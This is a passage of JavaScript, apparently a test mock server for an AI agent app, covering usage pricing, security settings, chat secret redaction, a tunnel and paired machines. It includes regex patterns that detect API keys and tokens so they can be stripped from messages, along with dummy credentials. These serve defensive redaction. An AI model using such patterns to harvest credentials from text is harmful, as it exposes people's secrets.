        const u = settingsCell(day, m, kind, kw);
        if (!u) continue;
        const key = `${m.provider}/${m.model}`;
        const billing = settingsBilling(m);
        if (!dayModels.has(key)) dayModels.set(key, { provider: m.provider, model: m.model, totals: panelsZero(), billing });
        if (!byModel.has(key)) {
          const price = settingsPrice(m);
          const custom = settingsState().prices.has(key);
          byModel.set(key, { provider: m.provider, model: m.model, totals: panelsZero(), billing, ...(price ? { price, price_source: custom ? 'custom' : 'builtin' } : {}) });
        }
        if (!byKind.has(kind)) byKind.set(kind, { kind, totals: panelsZero() });
        for (const into of [dayTotal, dayModels.get(key).totals, byModel.get(key).totals, byKind.get(kind).totals, total]) settingsAdd(into, u);
      }
    }
    if (dayTotal.requests) byDay.push({ day, totals: dayTotal, models: [...dayModels.values()] });
  }
  // Split only the table rows. The daily chart and subscription comparisons
  // still use the model totals, with each request counted once.
  const split = new Map();
  for (const row of usageRowsIn(from, to)) {
    const day = usageDay(row.ts, offsets);
    let d = byDay.find((x) => x.day === day);
    if (!d) {
      d = { day, totals: panelsZero(), models: [] };
      byDay.push(d);
      byDay.sort((a, b) => a.day.localeCompare(b.day));
    }
    const { provider, model, fast } = row;
    const key = `${provider}/${model}`;
    const m = [...models, ...USAGE_FIXTURE_MODELS].find((m) => `${m.provider}/${m.model}` === key) ?? { provider, model };
    const billing = settingsBilling(m);
    const standard = settingsPrice(m);
    const custom = settingsState().prices.has(key);
    const fastPrice = custom ? standard : m.fastPrice;
    const price = (fast && fastPrice) || standard;
    const source = custom ? 'custom' : USAGE_FIXTURE_MODELS.includes(m) ? 'catalog' : 'builtin';
    const origin = source === 'catalog' ? { source, checked_at: now() } : { source };
    const u = { requests: 1, input: row.input, output: row.output, cache_read: row.cache_read, cache_write: row.cache_write };
    if (price) {
      u.api_cost_usd = (u.input * price.input + u.output * price.output + u.cache_read * (price.cache_read ?? price.input) + u.cache_write * (price.cache_write ?? price.input)) / 1e6;
      if (billing !== 'subscription') u.cost_usd = u.api_cost_usd;
      if (fast && !fastPrice) {
        u.api_fast_price_fallback = true;
        if (u.cost_usd != null) u.cost_fast_price_fallback = true;
      }
    }
    let dm = d.models.find((m) => `${m.provider}/${m.model}` === key);
    if (!dm) d.models.push((dm = { provider, model, totals: panelsZero(), billing }));
    if (!byModel.has(key)) byModel.set(key, { provider, model, totals: panelsZero(), billing, ...(standard ? { price: standard, price_source: source, price_origin: origin } : {}) });
    if (!split.has(key)) {
      const agg = byModel.get(key);
      split.set(key, [{ ...agg, totals: { ...agg.totals } }]);
    }
    const rows = split.get(key);
    if (fast && !rows[1]) rows[1] = { provider, model, totals: panelsZero(), billing, fast, ...(price ? { price, price_source: source, price_origin: origin } : {}), ...(!fastPrice && standard ? { fast_price_fallback: true } : {}) };
    if (!byKind.has(row.kind)) byKind.set(row.kind, { kind: row.kind, totals: panelsZero() });
    for (const into of [d.totals, dm.totals, byModel.get(key).totals, byKind.get(row.kind).totals, total, rows[fast ? 1 : 0].totals]) settingsAdd(into, u);
  }
  const tokens = (t) => t.input + t.output + t.cache_read + t.cache_write;
  const byModelSorted = [...byModel.values()].sort((a, b) => tokens(b.totals) - tokens(a.totals));
  const tierRows = [...split.values()].some((rows) => rows[1])
    ? byModelSorted.flatMap((m) => split.get(`${m.provider}/${m.model}`)?.filter((r) => r.totals.requests) ?? [m])
    : undefined;
  const byUse = (a, b) => b.totals.input + b.totals.output - (a.totals.input + a.totals.output);
  const unpriced = [...new Set((tierRows ?? byModelSorted).filter((m) => m.totals.api_cost_usd == null && m.billing !== 'local').map((m) => `${m.provider}/${m.model}`))].sort();
  // Listed when used, set up (Claude Code), given a plan or with limits that haven't reset yet, like the server does.
  const credits = (provider) => {
    const c = settingsState().credits.get(provider);
    return c && now() - c.updated_at < 7 * DAY ? c : undefined;
  };
  const current = (provider) => credits(provider) || settingsLimits(provider).some((l) => l.resets_at != null && l.resets_at > now());
  // Every subscription account (accounts.rs), each with its own limits, under the name the user gave it.
  const subs = new Map(settingsState().subs);
  for (const x of state.providers) if ((x.kind === 'openai_codex' || x.kind === 'claude_code') && !subs.has(x.id)) subs.set(x.id, { label: x.name, plan: null, monthly_usd: null, extra: true });
  const builtIn = (provider) => provider === 'openai-codex' || provider === 'claude-code';
  const listed = ([provider, s]) => s.monthly_usd != null || byModel.size && [...byModel.values()].some((m) => m.provider === provider) || state.providers.some((x) => x.id === provider && (builtIn(provider) || x.authenticated)) || current(provider);
  const subscriptions = [...subs].filter(listed).map(([provider, s0]) => {
    const s = { ...s0, label: state.providers.find((x) => x.id === provider)?.name ?? s0.label };
    const used = [...byModel.values()].filter((m) => m.provider === provider);
    const api = used.filter((m) => m.totals.api_cost_usd != null);
    return {
      provider, label: s.label, ...(s.plan ? { plan: s.plan } : {}),
      ...(s.monthly_usd != null ? { monthly_usd: s.monthly_usd, period_usd: (s.monthly_usd * (to - from)) / (30.44 * DAY) } : {}),
      requests: used.reduce((n, m) => n + m.totals.requests, 0),
      ...(api.length ? { api_cost_usd: api.reduce((n, m) => n + m.totals.api_cost_usd, 0) } : {}),
      ...(api.some((m) => m.totals.api_fast_price_fallback) ? { api_fast_price_fallback: true } : {}),
      limits: settingsLimits(provider), credits: credits(provider),
      plan_note: !state.providers.find((x) => x.id === provider)?.authenticated
        ? 'Not signed in. Showing the last saved plan.'
        : s.detected_plan ? (provider.startsWith('claude')
          ? 'Follows the plan reported by your Claude Code. Checked when Usage opens (at most every 10 minutes) and while you use Claude.'
          : 'Follows your ChatGPT account. Checked at most every 10 minutes when Usage opens, and periodically.')
          : 'No automatic plan source is available. Your manual choice is kept.',
      ...(s.plan_changes?.length ? { plan_changes: [...s.plan_changes] } : {}),
    };
  });
  // A server from before the hours of a day knows neither `days_from` nor `first`.
  const old = state.usageNoHours, begin = Math.min(...(state.usageRowsOnly ? [] : [first.getTime()]), ...(state.usageRows ?? []).map((r) => r.ts));
  return { from, to, total, by_model: byModelSorted, by_model_tier: tierRows, by_kind: [...byKind.values()].sort(byUse), by_day: old ? byDay : byDay.filter((d) => d.day >= (p.days_from ?? '')), ...(to - from <= 25 * 3_600_000 && !old ? { by_hour: settingsHours(byDay, from, to, offsets) } : {}), unpriced, subscriptions, ...(!old && begin < Infinity ? { first: begin } : {}) };
}
/** One day by its hours: real rows in theirs, the made-up rest between nine and six. */
function settingsHours(byDay, from, to, offsets) {
  const hours = new Map();
  const add = (hour, m, u) => {
    if (!hours.has(hour)) hours.set(hour, { day: hour, totals: panelsZero(), models: [] });
    const h = hours.get(hour);
    let hm = h.models.find((x) => x.provider === m.provider && x.model === m.model);
    if (!hm) h.models.push((hm = { provider: m.provider, model: m.model, billing: m.billing, totals: panelsZero() }));
    for (const into of [h.totals, hm.totals]) settingsAdd(into, u);
  };
  for (const d of byDay)
    for (const m of d.models) {
      const rows = usageRowsIn(from, to).filter((r) => r.provider === m.provider && r.model === m.model && usageDay(r.ts, offsets) === d.day);
      const left = { ...m.totals };
      for (const r of rows) {
        const part = r.input + r.output + r.cache_read + r.cache_write, whole = m.totals.input + m.totals.output + m.totals.cache_read + m.totals.cache_write;
        const u = { requests: 1, input: r.input, output: r.output, cache_read: r.cache_read, cache_write: r.cache_write };
        for (const k of ['cost_usd', 'api_cost_usd']) if (m.totals[k] != null) u[k] = (m.totals[k] * part) / whole;
        add(usageHour(r.ts, offsets), m, u);
        for (const k in u) left[k] -= u[k];
      }
      for (let h = 9; left.requests > 0 && h < 18; h++) {
        const n = Math.ceil(left.requests / (18 - h)), share = n / left.requests, u = {};
        for (const k in left) if (typeof left[k] === 'number') left[k] -= u[k] = k === 'requests' ? n : k.endsWith('usd') ? left[k] * share : Math.round(left[k] * share);
        add(`${d.day} ${String(h).padStart(2, '0')}`, m, u);
      }
    }
  return [...hours.values()].sort((a, b) => a.day.localeCompare(b.day));
}
const settingsNumber = (v, what) => {
  if (typeof v !== 'number' || !Number.isFinite(v) || v < 0 || v > 1e6) throw badRequest(`${what} must be a number of US dollars`);
  return v;
};
/** ServerInfo.takes_typed (engine/security.rs `takes_typed`). */
const takesTyped = () => {
  const s = settingsState().security;
  return state.oldTyped ? {} : { takes_typed: s.save_secrets_from_chat ? s.secret_saving ?? 'auto' : 'off' };
};
/** Known API key formats typed into a chat: [pattern, variable name, what it is]. */
const SETTINGS_KEY_FORMATS = [
  [/\bsk-ant-[A-Za-z0-9_-]{20,}/g, 'ANTHROPIC_API_KEY', 'Anthropic API key'],
  [/\bsk-(?:proj-)?[A-Za-z0-9_-]{20,}/g, 'OPENAI_API_KEY', 'OpenAI API key'],
  [/\b(?:ghp|gho|ghu|ghs)_[A-Za-z0-9]{36}\b|\bgithub_pat_[A-Za-z0-9_]{40,}/g, 'GITHUB_TOKEN', 'GitHub token'],
  [/\bxox[abpors]-[A-Za-z0-9-]{10,}/g, 'SLACK_TOKEN', 'Slack token'],
  [/\bAIza[0-9A-Za-z_-]{35}\b/g, 'GOOGLE_API_KEY', 'Google API key'],
];
/** Stores `value` (the same value keeps its name; one another chat keeps doesn't count) → the variable name. The notice says its title.
 * `chat`: keep a new one for that chat alone ("ask" / "chat_only"); `known` collects values stored already; `from`: the chat it is typed in. */
function settingsKeep(value, base, saved, chat, known, from) {
  const same = [...state.secrets].find(([, s]) => s.kind === 'token' && s.value === value && (!s.chat || s.chat === chat))?.[0];
  let name = same ?? base;
  for (let n = 2; !same && state.secrets.has(name); n++) name = `${base}_${n}`;
  if (!same) {
    // What it is ("GitHub token", "OpenAI API key 2"), not where it came from (engine/security.rs store_found).
    saveSecret({ name, kind: 'token', description: suggestTitle(name, 'token', [], []), fields: { value } });
    const s = state.secrets.get(name);
    if (chat) s.chat = chat;
    s.from = from;
    saved.push({ name, what: s.description, vars: [`$${name}`] });
  } else if (!saved.some((s) => s.name === name)) settingsKnown(known, `$${name}`, state.secrets.get(name).description);
  return name;
}
const settingsKnown = (known, variable, title) => {
  const said = title ? `${variable} (${title})` : variable;
  if (!known.includes(said)) known.push(said);
};
/** engine/security.rs `store_typed`: a password a sentence names, as a login named by what it is for; a PIN or code as one value. → its `$NAME` */
function settingsTyped({ value, what, user }, saved, chat, known, from) {
  const login = /password$/.test(what);
  const variable = what.toUpperCase().replace('WI-FI', 'WIFI').replace(/Ä/g, 'AE').replace(/Ö/g, 'OE').replace(/Ü/g, 'UE').replace(/[^A-Z0-9]+/g, '_');
  const base = login ? variable.replace(/_?PASSWORD$/, '') || 'LOGIN' : variable;
  const varOf = (name) => `$${name}${login ? '_PASSWORD' : ''}`;
  const same = [...state.secrets].find(([n, s]) => (login ? s.fields?.password : s.value) === value && (!s.chat || s.chat === chat) && (!what.includes(' ') || n.replace(/_\d+$/, '') === base));
  if (same) {
    if (!saved.some((s) => s.name === same[0])) settingsKnown(known, varOf(same[0]), same[1].description || what);
    return varOf(same[0]);
  }
  let name = base, title = what;
  for (let n = 2; state.secrets.has(name); n++) name = `${base}_${n}`;
  for (let n = 2; [...state.secrets.values()].some((s) => s.description === title); n++) title = `${what} ${n}`;
  saveSecret({ name, kind: login ? 'login' : 'token', description: title, fields: { [login ? 'password' : 'value']: value, ...(login && user ? { username: user } : {}) } });
  if (chat) state.secrets.get(name).chat = chat;
  state.secrets.get(name).from = from;
  saved.push({ name, what: title, vars: [varOf(name)] });
  return varOf(name);
}
/** auth.rs `typed_values`: what is stored and long enough to be nothing else, with what stands for it in this chat; longest first. */
function settingsStored(info) {
  const usable = (s) => !info?.private && (!s.chat || s.chat === info?.id) && (!s.bots || s.bots.includes(info?.bot_id));
  return [...state.secrets].flatMap(([name, s]) => (s.kind === 'token' ? [['', s.value]] : Object.entries(s.fields ?? {}).filter(([f]) => !['username', 'email', 'url', 'totp'].includes(f)))
    .filter(([, value]) => value?.length >= 8)
    .map(([f, value]) => ({ value, title: s.description, instead: usable(s) ? `$${name}${f && `_${f.toUpperCase()}`}` : SETTINGS_STORED })))
    .sort((a, b) => b.value.length - a.value.length);
}
const SETTINGS_STORED = '[a stored secret]';
/** engine/security.rs `redact_text`: `value` as a word of its own. */
const settingsWord = (value) => new RegExp(`${/^[\p{L}\p{N}_]/u.test(value) ? '(?<![\\p{L}\\p{N}_])' : ''}${value.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}${/[\p{L}\p{N}_]$/u.test(value) ? '(?![\\p{L}\\p{N}_])' : ''}`, 'gu');
/** engine/security.rs `capture_with`: what the person typed without its passwords and keys, and the notices that say so. */
function settingsCapture(id, parts) {
  const security = settingsState().security, saved = [], known = [], removed = [], stored = [...settingsStored(state.sessions.get(id)?.info)];
  let others = false;
  if (!security.save_secrets_from_chat || !Array.isArray(parts)) return { content: parts, notes: [] };
  const mode = security.secret_saving ?? 'auto', hidden = !!state.sessions.get(id)?.info.private;
  const chat = mode === 'auto' || hidden ? null : id;
  const gone = (what) => { removed.push(what); return `[removed: ${what}]`; };
  const content = parts.map((c) => {
    if (c?.type !== 'text' || typeof c.text !== 'string' || ATTACHED_RE.test(c.text)) return c;
    let text = c.text;
    for (const [re, base, description] of SETTINGS_KEY_FORMATS) text = text.replace(re, (value) => hidden ? gone(description) : '$' + settingsKeep(value, base, saved, chat, known, id));
    if (!state.oldTyped) {
      let out = '', at = 0;
      const again = [];
      for (const f of findTyped(text)) {
        const instead = hidden ? gone(f.what) : settingsTyped(f, saved, chat, known, id);
        out += text.slice(at, f.start) + instead;
        at = f.end;
        again.push([f.value, instead]);
      }
      text = out + text.slice(at);
      for (const [value, instead] of again) text = text.split(value).join(instead);
    }
    // Stored before and typed again, in whatever words: its name will do.
    for (const { value, title, instead } of stored) {
      const without = text.replace(settingsWord(value), () => instead);
      if (without === text) continue;
      text = without;
      if (instead === SETTINGS_STORED) others = true;
      else if (!known.some((k) => k === instead || k.startsWith(`${instead} (`))) settingsKnown(known, instead, title);
    }
    return text === c.text ? c : { ...c, text };
  });
  const notes = [];
  if (known.length) notes.push({ kind: 'notice', level: 'info', text: `Your message held the stored secret${known.length > 1 ? 's' : ''} ${known.join(', ')}; the agent got the name instead.` });
  if (saved.length && (!chat || mode === 'chat_only')) notes.push(settingsNotice(saved, 'your message', chat ? 'Kept for this chat only: ' : undefined));
  else notes.push(...saved.map(settingsAsk));
  if (removed.length) notes.push({ kind: 'notice', level: 'warning', text: `Took ${removed.join(', ')} out of your message: private chats don't keep secrets. Add it in Settings → Privacy & safety → Passwords & keys to use it.` });
  if (others) notes.push({ kind: 'notice', level: 'info', text: 'Took a saved password or key out of your message: only certain bots may use it, or another chat keeps it, so this chat got neither the value nor its name.' });
  return { content, notes };
}
/** engine/security.rs: a card waiting for the user's answer about a secret kept for one chat. */
const SETTINGS_ASK = 'Save to Passwords & keys? ';
const settingsAsk = (s) => ({
  kind: 'notice',
  level: 'info',
  text: `${SETTINGS_ASK}${s.name} (${s.what}) was taken out of your message and is kept for this chat only until you decide; the agent uses it as ${s.vars.join(', ')} without seeing the value.`,
});
/** engine/security.rs `kept_notice`: a card or a one-item "Kept for this chat only" → [name, what, from, vars]. */
function settingsKept(text) {
  if (text.startsWith(SETTINGS_ASK)) {
    const m = /^(\S+) \(([^)]*)\) was taken out of your message[^;]*; the agent uses it as (.+) without seeing the value\.$/.exec(text.slice(SETTINGS_ASK.length));
    return m && [m[1], m[2], 'your message', m[3]];
  }
  if (!text.startsWith('Kept for this chat only: ')) return null;
  const m = /^(\S+) \(([^()]*)\)\. It was taken out of (.+?); the agent uses it as (.+) without seeing the value\.$/.exec(text.slice('Kept for this chat only: '.length));
  return m && [m[1], m[2], m[3], m[4]];
}
/** The notices in `rec` about `name` alone now say what the user chose. */
function settingsSettle(rec, name, choice) {
  const changed = [];
  for (const e of rec?.entries ?? []) {
    const k = e.kind === 'notice' ? settingsKept(e.text) : null;
    if (!k || k[0] !== name) continue;
    const [n, what, from, vars] = k;
    const item = [{ name: n, what, vars: [vars] }];
    const text = choice === 'forget'
      ? `Forgot ${n} (${what}): it was taken out of ${from} and isn't kept anywhere.`
      : settingsNotice(item, from, choice === 'save' ? 'Saved to Passwords & keys: ' : 'Kept for this chat only: ').text;
    if (text === e.text) continue;
    e.text = text;
    changed.push(clone(e));
  }
  if (changed.length) broadcast({ type: 'entries_changed', session_id: rec.info.id, entries: changed });
}
/** engine/security.rs `listed_notice` (saved, or with `prefix` kept for this chat only). */
const settingsNotice = (saved, from, prefix = 'Saved to Passwords & keys: ') => ({
  kind: 'notice',
  level: 'info',
  text: `${prefix}${saved.map((s) => `${s.name} (${s.what})`).join(', ')}. ${saved.length === 1 ? 'It was' : 'They were'} taken out of ${from}; the agent uses ${saved.length === 1 ? 'it' : 'them'} as ${saved.flatMap((s) => s.vars).join(', ')} without seeing the value.`,
});
Object.assign(handlers, {
  get_security: () => settingsSecurity(),
  set_security(p) {
    const s = settingsState().security;
    const next = { ...s };
    if (p.sandbox !== undefined) next.sandbox = oneOf(p.sandbox, ['auto', 'strict', 'off'], 'sandbox mode');
    if (p.folders !== undefined) {
      if (!Array.isArray(p.folders)) throw badRequest('folders must be a list');
      next.folders = [];
      for (const f of p.folders) {
        const path = expandHome(String(f?.path ?? '').trim()).replace(/(.)\/+$/, '$1');
        // The server's wording (engine/security.rs check_folders).
        if (!path.startsWith('/')) throw badRequest(`${f?.path} is not a full path.`);
        if (path === '/') throw badRequest('The whole disk can\'t be added. Pick a folder, or turn off “Ask before writing elsewhere?” in Privacy & safety.');
        if (SETTINGS_PROTECTED.some((d) => path === d || path.startsWith(d + '/'))) throw badRequest(`${f?.path} is inside Tessera's own data or settings. Agents never get those.`);
        if (!next.folders.some((x) => x.path === path)) next.folders.push({ path, write: f?.write === true });
      }
    }
    for (const k of ['ask_outside', 'redact_patterns', 'save_secrets_from_chat']) {
      if (p[k] === undefined) continue;
      if (typeof p[k] !== 'boolean') throw badRequest(`${k} must be true or false`);
      next[k] = p[k];
    }
    if (p.secret_saving !== undefined) next.secret_saving = oneOf(p.secret_saving, ['auto', 'ask', 'chat_only'], 'secret saving');
    if (p.secret_machines != null) next.secret_machines = oneOf(p.secret_machines, ['off', 'picked', 'all'], 'where saved passwords may be used');
    // Only machines the server knows (engine/security.rs).
    if (p.secret_machines_picked != null) next.secret_machines_picked = idList(p.secret_machines_picked).filter((id) => machinesState().some((m) => m.id === id));
    if (p.bot_handoff != null) next.bot_handoff = oneOf(p.bot_handoff, ['on', 'ask', 'off'], 'handing work to bots');
    // One freedom default for all devices: left out until set, then changed but never unset (engine/security.rs).
    if (p.default_permission != null) next.default_permission = permissionOf(p.default_permission);
    settingsState().security = next;
    return settingsSecurity();
  },
  mock_security(p) {
    const k = settingsState().kernel;
    // `windows: true` plays a Windows server: no sandbox, and new chats ask first until a device chooses.
    if (typeof p.windows === 'boolean') {
      k.windows = p.windows;
      Object.assign(k, p.windows
        ? { status: 'unavailable (Tessera has no command sandbox on Windows yet)', complete: false, hint: "Tessera can't sandbox the agent's commands on Windows yet: they run with your account's rights, so they could also read Tessera's own settings and keys. That's why new chats here start with \"Ask me\": each command and change waits for your OK (Settings → Privacy & safety changes it). For the sandbox, run the server on Linux." }
        : { status: 'on (namespaces + Landlock)', complete: true, hint: null });
    }
    if (typeof p.status === 'string') k.status = p.status;
    if (typeof p.complete === 'boolean') k.complete = p.complete;
    if (p.hint !== undefined) k.hint = p.hint;
    return settingsSecurity();
  },
  get_usage: async (p) => {
    recheckAccountPlans();
    // A slow line: a month is soon here, what is from before it comes later.
    if (state.usageLate && p.from < now() - 40 * 86_400_000) await sleep(state.usageLate);
    return settingsUsage(p);
  },
  // USAGE (tests): `mock_plan_limits { provider, limits, credits? }` sets what a provider last reported (null: nothing).
  mock_plan_limits(p) {
    const provider = String(need(p, 'provider'));
    if (p.limits == null) settingsState().limits.delete(provider);
    else if (!Array.isArray(p.limits)) throw badRequest('limits must be a list');
    else settingsState().limits.set(provider, p.limits.map((l) => ({ ...l })));
    if (p.credits == null) settingsState().credits.delete(provider);
    else settingsState().credits.set(provider, { ...p.credits });
    return settingsLimits(provider);
  },
  // Stage what the account will report. `expire` advances only this fixture's cooldown.
  mock_account_plan(p) {
    const prov = findProvider(need(p, 'provider'));
    const s = settingsState();
    if (p.plan != null) s.accountPlans.set(prov.id, String(p.plan));
    if (p.expire) s.planChecked.delete(prov.id);
    return { calls: s.planChecks.get(prov.id) ?? 0 };
  },
  set_subscription(p) {
    const sub = settingsState().subs.get(String(need(p, 'provider')));
    if (!sub) throw notFound(`No subscription sign-in named ${p.provider}`);
    if (p.monthly_usd != null && (settingsNumber(p.monthly_usd, 'The monthly price') > 100000)) throw badRequest('The monthly price must be at most 100000 US dollars');
    sub.plan = p.plan == null || !String(p.plan).trim() ? null : oneLine(String(p.plan), 80);
    sub.monthly_usd = p.monthly_usd == null ? null : p.monthly_usd;
    sub.auto_monthly_usd = null;
    return null;
  },
  set_model_price(p) {
    const key = `${need(p, 'provider')}/${need(p, 'model')}`;
    if (p.price == null) settingsState().prices.delete(key);
    else {
      const pr = p.price;
      settingsState().prices.set(key, {
        input: settingsNumber(pr.input, 'The input price'), output: settingsNumber(pr.output, 'The output price'),
        ...(pr.cache_read != null ? { cache_read: settingsNumber(pr.cache_read, 'The cache read price') } : {}),
        ...(pr.cache_write != null ? { cache_write: settingsNumber(pr.cache_write, 'The cache write price') } : {}),
      });
    }
    broadcast({type: 'providers_changed'});
    return null;
  },
  decide_chat_secret(p) {
    const name = String(need(p, 'name'));
    const choice = oneOf(need(p, 'choice'), ['save', 'chat_only', 'forget'], 'choice');
    const s = state.secrets.get(name);
    if (!s) throw notFound(`${name} isn't kept anymore`);
    if (!s.chat) throw badRequest(`${name} is in Passwords & keys already`);
    if (s.chat !== need(p, 'session_id')) throw badRequest(`${name} is kept for another chat`);
    const chat = s.chat;
    if (choice === 'save') delete s.chat;
    if (choice === 'forget') state.secrets.delete(name);
    settingsSettle(state.sessions.get(chat), name, choice);
    return null;
  },
  mock_secret_notice(p) {
    const rec = getRec(p);
    const name = String(p.name ?? 'LIBRARY_LOGIN');
    const fields = { username: 'ann', password: 'correct-horse-battery' };
    saveSecret({ name, kind: 'login', description: 'Library website', fields });
    // Every stored item that holds a value gets the variable instead.
    const swaps = Object.entries(fields).map(([f, v]) => [v, `$${name}_${f.toUpperCase()}`]);
    const changed = [];
    for (const e of rec.entries) {
      const before = JSON.stringify(e);
      let after = before;
      for (const [v, n] of swaps) after = after.split(v).join(n);
      if (after !== before) {
        Object.assign(e, JSON.parse(after));
        changed.push(clone(e));
      }
    }
    if (changed.length) broadcast({ type: 'entries_changed', session_id: rec.info.id, entries: changed });
    return addEntry(rec, settingsNotice([{ name, what: 'login', vars: swaps.map(([, n]) => n).sort() }], 'the conversation'));
  },
});
{
  const send = handlers.send;
  handlers.send = (p, conn) => {
    // Sent again because the answer got lost: taken once, as the server does.
    if (p?.client_id && !state.oldSends && state.sessions.get(p.session_id)?.taken?.includes(p.client_id)) return null;
    const { content, notes } = settingsCapture(p?.session_id, p?.content);
    const out = send({ ...p, content }, conn);
    const rec = state.sessions.get(p.session_id);
    if (rec) for (const n of notes) addEntry(rec, n);
    return out;
  };
  const edit = handlers.edit_queued;
  handlers.edit_queued = (p, conn) => {
    const { content: [part], notes } = settingsCapture(p?.session_id, [{ type: 'text', text: String(p?.text ?? '') }]);
    const out = edit({ ...p, text: part.text }, conn);
    const rec = state.sessions.get(p.session_id);
    if (rec) for (const n of notes) addEntry(rec, n);
    return out;
  };
}
// ─── end of security, usage pricing, passwords typed in chat ─────────────────

// ─── remote access state for the setup screens ──────────────────────────────
// `mock_tunnel { hostname?, running?, connected?, error?, key_expires_at? }` plays the Cloudflare tunnel's live
// state (tests): with a hostname and no tunnel yet it adds one as `cloudflare_setup` would (URL + the two Access
// headers, the key good for a year); `error: null` clears the error; `key_expires_at` sets when the devices' key
// runs out (unix seconds; null: unknown, as for tunnels set up before the server kept it); `{ remove: true }`
// drops it again. Adding or removing broadcasts `server_route_changed`. Returns RemoteStatus.
handlers.mock_tunnel = (p = {}) => {
  const r = state.remote;
  if (p.remove) {
    if (r.tunnel) r.urls = r.urls.filter((u) => u !== `https://${r.tunnel.hostname}`);
    r.headers = r.headers.filter(([k]) => k !== 'CF-Access-Client-Id' && k !== 'CF-Access-Client-Secret');
    r.tunnel = null;
    broadcast({ type: 'server_route_changed' });
    return remoteStatus();
  }
  if (!r.tunnel) {
    const hostname = String(p.hostname ?? 'tessera.example.com');
    const url = `https://${hostname}`;
    if (!r.urls.includes(url)) r.urls.push(url);
    const headers = new Map(r.headers);
    headers.set('CF-Access-Client-Id', `${hex(16)}.access`);
    headers.set('CF-Access-Client-Secret', hex(32));
    r.headers = [...headers];
    r.tunnel = { hostname, tunnel_id: crypto.randomUUID(), key_expires_at: Math.floor(now() / 1000) + KEY_LIFETIME };
    broadcast({ type: 'server_route_changed' });
  }
  for (const k of ['running', 'connected']) if (typeof p[k] === 'boolean') r.tunnel[k] = p[k];
  if ('error' in p) r.tunnel.error = p.error ? String(p.error) : null;
  if ('key_expires_at' in p) r.tunnel.key_expires_at = p.key_expires_at == null ? null : Number(p.key_expires_at);
  return remoteStatus();
};
// ─── end of remote access state ──────────────────────────────────────────────

// ─── machines: presets, who can use them, Devices ───────────────────────────
// `list_machines` → MachineInfo[] { id, name, os, version, online, last_seen, paused, scope: { folders, commands,
// ask, timeout_secs, desktop?, bots? }, sandbox, sandbox_ok, running, preset, home, recent }. `set_machine_paused
// { id, paused }` → MachineInfo; `revoke_machine { id }` → null (the machine drops off). Both broadcast
// `machines_changed`. Nothing here can turn a machine on or widen it: only the machine itself can (its terminal or
// its desktop app's local commands). Machines are paired devices: Desktop and the MacBook are in `list_devices` too
// (with `online`); nas runs only as a machine (no device entry).
// `mock_machines { list?: MachineInfo[] | [], online?: { id, online }, join?: { name, preset?, os? } }` replaces
// the list, flips one, or has a new computer join (as `tessera node enable '<link>'` would; tests).
// `ran: { id, action, target, chat, outcome }`: an agent's action started and ended there (`activity`, both times).
// Chats: "build it on Desktop" (on a machine's name) or "check my machines" runs the `machines` tool:
// `run` (asks first, unless the chat is YOLO) and `list`.
function machinesState() {
  if (!state.machines) {
    const t = now();
    state.machines = [
      {
        id: 'dev_desktop', name: 'Desktop', os: 'linux x86_64', online: true, last_seen: t, paused: false, version: '0.1.0',
        sandbox: 'on (namespaces + Landlock)', sandbox_ok: true, running: 0, preset: 'work_in_folders', home: HOME,
        features: ['sandbox', 'terminal', 'admin', 'webviews', 'desktop_session', 'desktop_capture', 'picture_read'],
        scope: { folders: [{ path: `${HOME}/proj`, write: true }], commands: true, ask: 'always', timeout_secs: 300, webviews: true },
        recent: [
          { ts: t - 2 * MIN, action: 'run', target: 'cargo build --release', chat: 'Build the site', outcome: 'done' },
          { ts: t - 9 * MIN, action: 'read', target: `${HOME}/proj/README.md`, chat: 'Build the site', outcome: 'done' },
          { ts: t - 40 * MIN, action: 'write', target: `${HOME}/.bashrc`, chat: 'Tidy up', outcome: 'refused' },
        ],
      },
      {
        id: 'dev_nas', name: 'nas', os: 'linux aarch64', online: false, last_seen: t - 2 * 3600_000, paused: false, version: '0.1.0',
        sandbox: 'partial (namespaces only)', sandbox_ok: false, running: 0, preset: 'custom', home: '/home/admin',
        scope: { folders: [{ path: '/srv/media', write: false }], commands: true, ask: 'risky', timeout_secs: 60, bots: [FORGE] },
        recent: [{ ts: t - 3 * 3600_000, action: 'list', target: '/srv/media', chat: 'Nightly check · 03:00', bot: 'Forge', outcome: 'done' }],
      },
      {
        id: 'dev_mbp', name: 'MacBook', os: 'macos aarch64', online: true, last_seen: t, paused: true, version: '0.1.0',
        sandbox: 'off (no sandbox on macOS yet)', sandbox_ok: false, running: 0, preset: 'look_only', home: '/Users/me',
        scope: { folders: [], commands: false, ask: 'chat', timeout_secs: 900 }, recent: [],
      },
    ];
    // Desktop and the MacBook are paired devices too (as machines always are on a real server).
    for (const m of state.machines.filter((x) => x.id !== 'dev_nas'))
      if (!state.devices.some((d) => d.id === m.id)) state.devices.push({ id: m.id, name: m.name, created_at: t - 30 * DAY, last_seen: m.last_seen, current: false, version: VERSION });
  }
  return state.machines;
}
/** A device is online while it has a connection here, or (for the mock's machines) while its machine is. */
function deviceOnline(id) {
  return [...clients].some((c) => c.deviceId === id) || !!(state.machines ?? []).find((m) => m.id === id)?.online;
}
const machineCopy = (m) => ({ ...m, recent: (m.recent ?? []).map((a) => ({ ...a })), scope: { ...m.scope, folders: m.scope.folders.map((f) => ({ ...f })), ...(m.scope.bots ? { bots: [...m.scope.bots] } : {}) } });
function machineById(id) {
  const m = machinesState().find((x) => x.id === id);
  if (!m) throw notFound(`no machine \`${id}\``);
  return m;
}
Object.assign(handlers, {
  list_machines: () => machinesState().map(machineCopy),
  set_machine_paused(p = {}) {
    const m = machineById(String(p.id ?? ''));
    if (typeof p.paused !== 'boolean') throw badRequest('missing field `paused`');
    m.paused = p.paused; // resuming never widens: the scope is the machine's own
    broadcast({ type: 'machines_changed' });
    return machineCopy(m);
  },
  revoke_machine(p = {}) {
    const m = machineById(String(p.id ?? ''));
    state.machines = machinesState().filter((x) => x !== m);
    // Saved passwords allowed there aren't any more (auth.rs forget, engine/security.rs forget_secret_machine).
    if (m) {
      for (const sec of state.secrets.values()) if (sec.on_machines?.includes(m.id)) sec.on_machines = sec.on_machines.filter((x) => x !== m.id);
      const sx = settingsState().security;
      sx.secret_machines_picked = sx.secret_machines_picked.filter((x) => x !== m.id);
    }
    broadcast({ type: 'machines_changed' });
    return null;
  },
  mock_machines(p = {}) {
    if (p.ran) {
      const { id, ...a } = p.ran, m = machineById(id);
      m.running++;
      broadcast({ type: 'machines_changed', activity: true });
      m.running--;
      m.recent = [{ ts: now(), ...a }, ...m.recent].slice(0, 50);
      broadcast({ type: 'machines_changed', activity: true });
      return null;
    }
